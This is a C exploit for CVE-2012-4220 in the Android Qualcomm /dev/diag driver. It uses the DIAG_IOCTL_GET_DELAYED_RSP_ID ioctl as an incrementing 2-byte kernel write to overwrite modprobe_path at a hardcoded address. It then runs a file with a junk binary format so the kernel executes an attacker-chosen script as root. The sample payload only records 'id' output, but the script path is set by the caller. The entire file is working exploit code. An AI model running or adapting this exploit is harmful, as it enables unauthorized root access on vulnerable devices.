/* CVE-2012-4220: diag DIAG_IOCTL_GET_DELAYED_RSP_ID gives a 2-byte kernel write of a
 * monotonically increasing 16-bit id. Write the halfwords of a new modprobe_path in
 * ascending value order, then trigger request_module() with an unknown binary format. */
#include <stdio.h>
#include <stdint.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <sys/ioctl.h>
#include <sys/stat.h>
#include <sys/wait.h>

#define DIAG_IOCTL_GET_DELAYED_RSP_ID 8
#define MODPROBE_PATH ((unsigned long)0xc0745ca4)

struct diagpkt_delay_params { void *rsp_ptr; int size; int *num_bytes_ptr; };
static int diagfd = -1;

static int get_current(void)
{
	uint16_t v = 0; int nb = 0;
	struct diagpkt_delay_params p = { &v, 2, &nb };
	if (ioctl(diagfd, DIAG_IOCTL_GET_DELAYED_RSP_ID, &p) < 0) return -1;
	return v;
}

static int write16(unsigned long addr, uint16_t target)
{
	int cur = get_current();
	if (cur < 0) return -1;
	unsigned long n = (uint16_t)(target - (uint16_t)cur);
	if (n == 0) n = 65536;
	for (unsigned long i = 0; i < n; i++) {
		int unused;
		struct diagpkt_delay_params p = { (void *)addr, 2, &unused };
		if (ioctl(diagfd, DIAG_IOCTL_GET_DELAYED_RSP_ID, &p) < 0) return -1;
	}
	return 0;
}

struct hw { unsigned long addr; uint16_t value; };

static int cmp(const void *a, const void *b)
{
	uint16_t x = ((const struct hw *)a)->value, y = ((const struct hw *)b)->value;
	return (x > y) - (x < y);
}

int main(int argc, char **argv)
{
	const char *path = argc > 1 ? argv[1] : "/data/local/tmp/r";
	diagfd = open("/dev/diag", O_RDWR);
	if (diagfd < 0) { perror("/dev/diag"); return 2; }

	/* payload the kernel will run as root */
	FILE *f = fopen(path, "w");
	if (!f) { perror("script"); return 2; }
	fprintf(f, "#!/system/bin/sh\n");
	fprintf(f, "/system/bin/id > /data/local/tmp/root-id.txt 2>&1\n");
	fprintf(f, "/system/bin/cat /proc/version >> /data/local/tmp/root-id.txt 2>&1\n");
	fclose(f);
	chmod(path, 0755);

	size_t len = strlen(path) + 1;
	int n = (len + 1) / 2;
	struct hw *w = calloc(n, sizeof *w);
	for (int i = 0; i < n; i++) {
		uint8_t lo = (uint8_t)path[i * 2];
		uint8_t hi = (i * 2 + 1 < len) ? (uint8_t)path[i * 2 + 1] : 0;
		w[i].addr = MODPROBE_PATH + i * 2;
		w[i].value = (uint16_t)(lo | (hi << 8));
	}
	qsort(w, n, sizeof *w, cmp);
	for (int i = 0; i < n; i++) {
		printf("write %04x -> %lx\n", w[i].value, w[i].addr);
		if (write16(w[i].addr, w[i].value) < 0) { printf("write failed\n"); return 3; }
	}
	fflush(stdout);

	char buf[64] = {0};
	int mf = open("/proc/sys/kernel/modprobe", O_RDONLY);
	if (mf >= 0) { ssize_t r = read(mf, buf, sizeof buf - 1); close(mf); if (r > 0) buf[strcspn(buf, "\n")] = 0; }
	printf("modprobe_path now: '%s'\n", buf);

	const char *trig = "/data/local/tmp/trig";
	int tf = open(trig, O_WRONLY | O_CREAT | O_TRUNC, 0755);
	unsigned char junk[4] = { 0xff, 0xff, 0xff, 0xff };
	write(tf, junk, 4); close(tf); chmod(trig, 0755);

	pid_t pid = fork();
	if (pid == 0) { char *a[] = { (char *)trig, NULL }; execve(trig, a, NULL); _exit(127); }
	int st; waitpid(pid, &st, 0);
	sleep(1);
	printf("done\n");
	return 0;
}
